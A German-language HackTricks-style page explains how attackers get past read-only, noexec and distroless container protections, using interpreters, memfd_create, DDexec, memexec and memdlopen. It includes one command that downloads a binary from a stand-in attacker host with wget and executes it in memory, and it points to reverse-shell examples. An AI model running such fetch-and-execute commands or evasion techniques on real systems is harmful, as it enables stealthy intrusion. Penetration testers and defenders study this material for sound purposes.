# <span class="translation-source-anchor" id="bypass-fs-protections-read-only--no-exec--distroless"></span>Dateisystemschutz umgehen: schreibgeschützt / keine Ausführung / Distroless

{{#include ../../../../banners/hacktricks-training.md}}

## Videos

In den folgenden Videos werden die auf dieser Seite erwähnten Techniken ausführlicher erklärt:<sup>[[1]](#references)[[2]](#references)</sup>

- [**DEF CON 31 – Linux-Speichermanipulation für Tarnung und Umgehung untersuchen**](https://www.youtube.com/watch?v=poHirez8jk4).<sup>[[1]](#references)</sup>
- [**Heimliche Infiltrationen mit DDexec-ng und dlopen() im Arbeitsspeicher – HackTricks Track 2023**](https://www.youtube.com/watch?v=VM_gjjiARaU).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="read-only--no-exec-scenario"></span>Szenario: schreibgeschützt / keine Ausführung

In einem Container können Sie das Root-Dateisystem schreibgeschützt einhängen, indem Sie im Sicherheitskontext **`readOnlyRootFilesystem: true`** festlegen.<sup>[[3]](#references)</sup> Zum Beispiel:

<pre class="language-yaml"><code class="lang-yaml">apiVersion: v1
kind: Pod
metadata:
  name: alpine-pod
spec:
  containers:
  - name: alpine
    image: alpine
    securityContext:
<strong>      readOnlyRootFilesystem: true
</strong>    command: ["sh", "-c", "while true; do sleep 1000; done"]
</code></pre>

Ein schreibgeschütztes Root-Dateisystem macht separat eingehängte Volumes nicht schreibgeschützt. Docker behandelt **`/dev/shm`** als IPC-Einhängung, während tmpfs-Optionen wie `rw` und `noexec` Laufzeitkonfigurationsentscheidungen sind. Prüfen Sie die Einhängeoptionen des Zielcontainers, bevor Sie sich auf eines dieser Verhaltensweisen verlassen.<sup>[[4]](#references)[[5]](#references)</sup>

> [!WARNING]
> Aus Red-Team-Sicht kann diese Kombination das Herunterladen und Ausführen von Binärdateien erschweren, die nicht bereits verfügbar sind (zum Beispiel Backdoors oder Aufzählungstools).<sup>[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="easiest-bypass-scripts"></span>Einfachste Umgehung: Skripte

Eine `noexec`-Einhängung verhindert die direkte Ausführung von Binärdateien auf dieser Einhängung, ein Interpreter kann ein Skript jedoch weiterhin lesen und interpretieren. Wenn `sh` oder `python` vorhanden ist, können Sie daher ein Shell- oder Python-Skript über den jeweiligen Interpreter ausführen.<sup>[[5]](#references)</sup>

Das hilft nicht, wenn das benötigte Tool selbst eine Binärdatei ist.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="memory-bypasses"></span>Umgehungen über den Arbeitsspeicher

Wenn die direkte Ausführung von einem eingehängten Pfad blockiert wird, besteht eine Möglichkeit darin, die ELF-Datei in den Arbeitsspeicher zu laden und über einen Pfad im Arbeitsspeicher auszuführen. Dadurch wird die `noexec`-Prüfung für diese Einhängung umgangen, andere Kernel-, Berechtigungs- oder Richtlinienkontrollen bleiben jedoch bestehen.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="fd--exec-syscall-bypass"></span>Umgehung über Dateideskriptor und exec-Systemaufruf

Wenn eine Skriptlaufzeitumgebung auf die entsprechende Linux-Schnittstelle zugreifen kann, kann sie mit **`memfd_create(2)`** einen anonymen, RAM-gestützten Dateideskriptor erstellen, die ELF-Bytes hineinschreiben und einen dateideskriptorbasierten Ausführungspfad verwenden. Das Projekt [**fileless-elf-exec**](https://github.com/nnsee/fileless-elf-exec) erzeugt komprimierten und Base64-kodierten Python-, Perl- oder Ruby-Code für diesen Ablauf.<sup>[[6]](#references)[[7]](#references)</sup>

Das Projekt dokumentiert derzeit Python-, Perl- und Ruby-Ziele. PHP oder Node erfordern eine andere laufzeitspezifische Technik oder Erweiterung. Dass für eine Sprache kein Generator vorhanden ist, bedeutet daher nicht, dass die Ausführung im Arbeitsspeicher unmöglich ist.<sup>[[6]](#references)[[12]](#references)</sup>

Unter [Linux Fileless Execution](../../../post-exploitation/linux-fileless-execution.md) finden Sie einen umfassenderen Überblick über die Ausführung anonymer Dateien, verwandte Staging-Muster sowie Erkennung und forensische Datenerfassung.

> [!WARNING]
> Eine reguläre ausführbare Datei, die nach **`/dev/shm`** geschrieben wird, unterliegt weiterhin der Einstellung **`noexec`** dieser Einhängung. Allein das Öffnen über einen gewöhnlichen Dateideskriptor ändert nichts an den Einhängerichtlinien.<sup>[[5]](#references)</sup>
>
> Die genaue Methode zur Ausführung im Arbeitsspeicher hängt außerdem von der Laufzeitumgebung, der Architektur, dem Kernel und den verfügbaren Berechtigungen ab.<sup>[[6]](#references)[[7]](#references)[[12]](#references)</sup>

### DDexec / EverythingExec

[**DDexec / EverythingExec**](https://github.com/arget13/DDexec) schreibt über **`/proc/self/mem`** einen Stager und Loader in den laufenden Shell-Prozess und übergibt dann die Kontrolle an diesen Code.<sup>[[8]](#references)</sup>

Dadurch kann der Prozess eine bereitgestellte Binärdatei laden, ohne sie zuvor auf einem ausführbaren Dateisystem abzulegen.<sup>[[8]](#references)</sup>

> [!TIP]
> **DDexec / EverythingExec** kann Shellcode oder eine Binärdatei aus dem **Speicher** laden und **ausführen** .<sup>[[8]](#references)</sup>

```bash
# Basic example
wget -O- https://attacker.com/binary.elf | base64 -w0 | bash ddexec.sh argv0 foo bar
```

Weitere Informationen zu dieser Technik finden Sie auf GitHub oder hier:

{{#ref}}
ddexec.md
{{#endref}}

### MemExec

[**Memexec**](https://github.com/arget13/memexec) ist eine daemonisierte DDexec-Implementierung. Der Daemon wartet auf Anfragen mit Argumenten und rohen Programmbytes, erstellt für jedes Programm einen Kindprozess, der es lädt und ausführt, und läuft selbst als Server weiter.<sup>[[9]](#references)</sup>

Das Repository enthält unter [a.php](https://github.com/arget13/memexec/blob/main/a.php) ein Beispiel für die Verwendung von **memexec, um Binärdateien über eine PHP-Reverse-Shell auszuführen** .<sup>[[9]](#references)</sup>

### Memdlopen

Mit einem ähnlichen Zweck wie DDexec ist [**memdlopen**](https://github.com/arget13/memdlopen) eine dateilose Implementierung von `dlopen()` für ein Shared Object oder ein Programm. Die README-Datei dokumentiert derzeit die Unterstützung für ARM64. Prüfen Sie daher vor der Verwendung die Zielarchitektur.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="distroless-bypass"></span>Distroless-Umgehung

Eine ausführliche Erklärung dazu, **was Distroless eigentlich ist**, wann es hilfreich ist und wann nicht und wie es die Post-Exploitation-Praxis in Containern verändert, finden Sie hier:

{{#ref}}
../../../containers-namespaces/container-security/distroless.md
{{#endref}}

### <span class="translation-source-anchor" id="what-is-distroless"></span>Was ist Distroless?

Distroless-Images enthalten nur die Anwendung und ihre Laufzeitabhängigkeiten; die offiziellen Images enthalten keine Paketmanager, Shells oder anderen Programme, die in einer standardmäßigen Linux-Distribution erwartet werden.<sup>[[11]](#references)</sup>

Wenn das Laufzeit-Image auf diese Abhängigkeiten beschränkt wird, verringert sich die in der Produktionsumgebung vorhandene Softwaremenge sowie der Umfang der zu überprüfenden und nachzuverfolgenden Software.<sup>[[11]](#references)</sup>

### Reverse-Shell

In einem Distroless-Container finden Sie möglicherweise **weder `sh` noch `bash` für eine reguläre Shell** noch gängige Dienstprogramme wie `ls`, `whoami` oder `id`.<sup>[[11]](#references)</sup>

> [!WARNING]
> Daher funktionieren eine übliche Shell-basierte Reverse-Shell oder eine auf Dienstprogrammen basierende Aufzählung möglicherweise nicht.<sup>[[11]](#references)</sup>

Wenn die kompromittierte Anwendung eine Sprachlaufzeit enthält (zum Beispiel Python für eine Flask-Anwendung oder Node.js für eine Node-Anwendung), kann eine RCE diese Laufzeit möglicherweise weiterhin für einen Befehlskanal und die Systemanalyse über ihre APIs nutzen.<sup>[[11]](#references)[[12]](#references)</sup>

> [!TIP]
> Verwenden Sie die verfügbare Skriptsprache, um **das System aufzuzählen** und dabei die Möglichkeiten der Sprache zu nutzen.<sup>[[12]](#references)</sup>

Wenn es keine **schreibgeschützten/no-exec-Schutzmaßnahmen** gibt, kann ein Befehlskanal Binärdateien auf einem beschreibbaren, ausführbaren Mount ablegen und ausführen; überprüfen Sie zuvor die Mount-Optionen und Berechtigungen.<sup>[[4]](#references)[[5]](#references)</sup>

> [!TIP]
> Sind solche Schutzmaßnahmen vorhanden, nutzen Sie, sofern Laufzeitumgebung, Kernel und Berechtigungen es zulassen, die **oben beschriebenen Techniken zur Speicherausführung** .<sup>[[6]](#references)[[8]](#references)[[10]](#references)</sup>

Unter [**DistrolessRCE**](https://github.com/carlospolop/DistrolessRCE) finden Sie **Beispiele** dafür, wie sich RCE-Schwachstellen ausnutzen lassen, um **Reverse-Shells** in Skriptsprachen einzurichten und Binärdateien aus dem Speicher auszuführen.<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [DEF CON 31 – Untersuchung der Manipulation des Linux-Speichers für Tarnung und Umgehung](https://www.youtube.com/watch?v=poHirez8jk4)
- [2] [Tarnkappenangriffe mit DDexec-ng und In-Memory-dlopen() – HackTricks Track 2023](https://www.youtube.com/watch?v=VM_gjjiARaU)
- [3] [Sicherheitskontext für einen Pod oder Container konfigurieren](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/)
- [4] [docker container run](https://docs.docker.com/reference/cli/docker/container/run)
- [5] [mount(8) – Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/mount.8.html)
- [6] [fileless-elf-exec](https://github.com/nnsee/fileless-elf-exec)
- [7] [memfd_create(2) – Linux-Handbuchseite](https://man7.org/linux/man-pages/man2/memfd_create.2.html)
- [8] [DDexec](https://github.com/arget13/DDexec)
- [9] [memexec](https://github.com/arget13/memexec)
- [10] [memdlopen](https://github.com/arget13/memdlopen)
- [11] [GoogleContainerTools/distroless](https://github.com/GoogleContainerTools/distroless)
- [12] [DistrolessRCE](https://github.com/carlospolop/DistrolessRCE)

{{#include ../../../../banners/hacktricks-training.md}}
